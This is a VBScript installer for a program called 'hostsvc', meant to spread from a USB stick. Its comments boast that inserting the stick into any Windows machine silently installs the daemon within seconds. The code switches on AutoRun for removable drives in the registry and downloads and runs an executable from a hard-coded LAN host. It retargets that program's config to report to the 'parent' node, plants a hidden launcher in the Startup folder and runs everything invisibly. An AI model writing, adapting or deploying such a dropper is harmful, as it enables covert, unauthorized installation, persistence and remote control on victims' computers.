' install.vbs — one-click USB installer for hostsvc.
'
' Carried on the flash drive together with hostsvc.exe + config.toml (the
' fallback source). It first tries to download both files from the parent
' node's HTTP dashboard (the URL constant below); only if that fails does it
' use the copies on the stick.
'
' Then it:
'   1. enables AutoRun for removable drives (HKCU NoDriveTypeAutoRun) so a
'      stick's autorun.inf open= fires on insert — no click needed
'   2. installs exe + config into %ProgramData%\hostsvc\
'   3. patches collector/seeds so the child reports to the parent
'   4. writes a hidden autostart launcher into the Startup folder
'   5. starts the daemon hidden and confirms with a MsgBox.
'
' Run by double-click; no admin rights needed.
'
' Stick mode (SILENT = True): no windows, no dialogs — plug the stick into
' any Windows machine (autorun.inf triggers this script) and the daemon
' appears within seconds. If a daemon already runs on the machine, the
' script exits silently (idempotent re-insert). Set SILENT = False to get
' the confirmation MsgBox back for manual runs.

Option Explicit

' Stick mode: True = fully silent (autorun-friendly).
Dim SILENT
SILENT = True

Dim PARENT_HOST, PARENT_HTTP_PORT, PARENT_LISTEN_PORT, PARENT_URL
PARENT_HOST = "192.168.178.68"        ' node-01's Wi-Fi address
PARENT_HTTP_PORT = 41237              ' node-01's dashboard port
PARENT_LISTEN_PORT = 41235            ' node-01's wire port (heartbeat + dial-back)
PARENT_URL = "http://" & PARENT_HOST & ":" & PARENT_HTTP_PORT

Dim fso, shell, stick, dirPath, exePath, cfgPath
Set fso = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")
stick = fso.GetParentFolderName(WScript.ScriptFullName)
dirPath = shell.ExpandEnvironmentStrings("%ProgramData%") & "\hostsvc"
exePath = dirPath & "\hostsvc.exe"
cfgPath = dirPath & "\config.toml"

' Trace: every run leaves a timestamp in %TEMP%\hostsvc-install.log, so a
' zero-click insert can be proven even when the script exits silently.
Log "run start"

' ---- Idempotence: if any hostsvc daemon already runs here, stay silent.
Dim wmi, proc, already
already = False
On Error Resume Next
Set wmi = GetObject("winmgmts:")
For Each proc In wmi.ExecQuery("Select ProcessId from Win32_Process where Name = 'hostsvc.exe'")
    already = True
Next
On Error GoTo 0
If already Then
    Log "already running - silent exit"
    WScript.Quit 0
End If

' ---- Enable AutoRun for removable drives (HKCU) so the stick's
' ---- autorun.inf open= fires on insert without a click. Windows default
' ---- is 0xBD (removable drives excluded); clearing the DRIVE_REMOVABLE
' ---- bit (0x04) -> 0xB9. Best effort: an unwritable key keeps the default.
On Error Resume Next
shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\NoDriveTypeAutoRun", &HB9, "REG_DWORD"
On Error GoTo 0

If Not fso.FolderExists(dirPath) Then fso.CreateFolder dirPath

' ---- hostsvc.exe: HTTP first, stick as fallback
Dim bytes, exeOk
exeOk = False
bytes = DownloadBytes(PARENT_URL & "/hostsvc.exe")
If Not IsEmpty(bytes) Then
    SaveBinary exePath, bytes
    exeOk = True
Else
    If fso.FileExists(stick & "\hostsvc.exe") Then
        fso.CopyFile stick & "\hostsvc.exe", exePath, True
        exeOk = True
    End If
End If

' ---- config.toml: HTTP first, stick as fallback; then retarget collector/seeds
Dim cfgText
cfgText = DownloadText(PARENT_URL & "/config.toml")
If cfgText = "" Then
    If fso.FileExists(stick & "\config.toml") Then
        cfgText = fso.OpenTextFile(stick & "\config.toml", 1).ReadAll
    End If
End If
If cfgText <> "" Then
    ' Point the child at the parent instead of localhost. The searched
    ' strings match the parent's config.toml; if it ever changes, the
    ' replace is a silent no-op (other channels still work).
    cfgText = Replace(cfgText, _
        "collector = ""127.0.0.1:41235""", _
        "collector = """ & PARENT_HOST & ":" & PARENT_LISTEN_PORT & """")
    cfgText = Replace(cfgText, _
        "seeds = [""127.0.0.1:42235""]", _
        "seeds = [""" & PARENT_HOST & ":" & PARENT_LISTEN_PORT & """]")
    ' Give the child its own display name instead of cloning the parent's.
    Dim compName
    compName = shell.ExpandEnvironmentStrings("%COMPUTERNAME%")
    cfgText = Replace(cfgText, "name = ""node-01""", "name = """ & compName & """")
    SaveText cfgPath, cfgText
End If

If Not exeOk Then
    If Not SILENT Then
        MsgBox "hostsvc.exe не получен: дашборд " & PARENT_URL & " недоступен" & vbCrLf & _
               "и на флешке его нет. Проверьте кабель/URL и повторите.", _
               vbExclamation, "hostsvc"
    End If
    WScript.Quit 1
End If

' ---- Hidden autostart launcher in the Startup folder
Dim startup, launcher, launcherText
startup = shell.ExpandEnvironmentStrings("%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup")
launcher = startup & "\hostsvc.vbs"
launcherText = "' Hidden autostart launcher for hostsvc (written by install.vbs)." & vbCrLf & _
    "Set sh = CreateObject(""WScript.Shell"")" & vbCrLf & _
    "sh.Run " & Chr(34) & Chr(34) & Chr(34) & exePath & Chr(34) & Chr(34) & _
    " --config " & Chr(34) & Chr(34) & cfgPath & Chr(34) & Chr(34) & Chr(34) & ", 0, False" & vbCrLf
fso.CreateTextFile(launcher, True).Write launcherText

' ---- Launch hidden and confirm (confirmation skipped in stick mode)
shell.Run Chr(34) & exePath & Chr(34) & " --config " & Chr(34) & cfgPath & Chr(34), 0, False
Log "installed + started daemon"
If Not SILENT Then
    MsgBox "hostsvc установлен в " & dirPath & "." & vbCrLf & _
           "Узел запущен скрыто и добавлен в автозапуск (папка Startup).", _
           vbInformation, "hostsvc"
End If

' ---- Helpers

Function DownloadBytes(url)
    DownloadBytes = Empty
    On Error Resume Next
    Dim http: Set http = CreateObject("MSXML2.XMLHTTP")
    http.Open "GET", url, False
    http.Send
    If Err.Number <> 0 Then Exit Function
    If http.Status = 200 Then DownloadBytes = http.responseBody
End Function

Function DownloadText(url)
    DownloadText = ""
    On Error Resume Next
    Dim http: Set http = CreateObject("MSXML2.XMLHTTP")
    http.Open "GET", url, False
    http.Send
    If Err.Number <> 0 Then Exit Function
    If http.Status = 200 Then DownloadText = http.responseText
End Function

Sub SaveBinary(path, bytes)
    Dim stm: Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.Write bytes
    stm.SaveToFile path, 2
    stm.Close
End Sub

Sub SaveText(path, txt)
    ' ISO-8859-1 = no BOM, which Rust's toml parser would choke on.
    ' All config values are ASCII, so this is byte-exact for them.
    Dim stm: Set stm = CreateObject("ADODB.Stream")
    stm.Type = 2
    stm.Charset = "ISO-8859-1"
    stm.Open
    stm.WriteText txt
    stm.SaveToFile path, 2
    stm.Close
End Sub

Sub Log(msg)
    ' Append one line to %TEMP%\hostsvc-install.log (proof-of-run trace).
    On Error Resume Next
    Dim t: Set t = fso.OpenTextFile(shell.ExpandEnvironmentStrings("%TEMP%") & "\hostsvc-install.log", 8, True)
    t.WriteLine Now & "  " & msg
    t.Close
End Sub
